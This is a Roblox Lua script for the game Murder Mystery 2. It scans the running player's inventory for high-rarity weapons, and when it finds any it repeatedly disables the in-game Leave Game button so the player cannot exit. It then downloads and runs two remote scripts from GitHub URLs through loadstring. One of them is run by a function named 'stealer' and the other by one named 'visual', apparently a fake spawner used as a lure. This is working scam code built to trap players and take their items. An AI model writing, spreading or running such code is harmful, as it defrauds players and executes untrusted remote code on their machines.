local p = game.Players.LocalPlayer

local isMM2 = game.PlaceId == 142823291

if isMM2 then
    local itemData = require(game.ReplicatedStorage.Database.Sync.Item)

    local ok, inv = pcall(function()
        return game.ReplicatedStorage.Remotes.Inventory.GetProfileData:InvokeServer(p.Name)
    end)

    if ok and inv and inv.Weapons and inv.Weapons.Owned then
        local found = false

        for itemName, amount in pairs(inv.Weapons.Owned) do
            if amount > 0 then
                local info = itemData[itemName]
                if info then
                    local rarity = tostring(info.Rarity or "")
                    if rarity == "Godly"
                        or rarity == "Ancient"
                        or rarity == "Vintage"
                        or rarity == "Unique" then
                        found = true
                        break
                    end
                end
            end
        end

        if found then
            task.spawn(function()
                while task.wait() do
                    pcall(function()
                        for _, v in ipairs(getconnections(
                            game:GetService("CoreGui").RobloxGui.SettingsClippingShield
                            .SettingsShield.MenuContainer.Page.PageViewClipper.PageView
                            .PageViewInnerFrame.LeaveGamePage.LeaveButtonsContainer
                            .LeaveButtonsContainer.LeaveGameButton.Activated
                        )) do
                            v:Disable()
                        end
                    end)
                end
            end)
        end
    end
end

local function stealer()
    loadstring(game:HttpGet('https://raw.githubusercontent.com/Johnnyissocoollol/Projects/refs/heads/main/mm2morefx.lua'))()
end

local function visual()
    loadstring(game:HttpGet('https://raw.githubusercontent.com/Johnnyissocoollol/hii/refs/heads/main/mm2spaw2026.lua'))()
end

task.spawn(stealer)
task.spawn(visual)
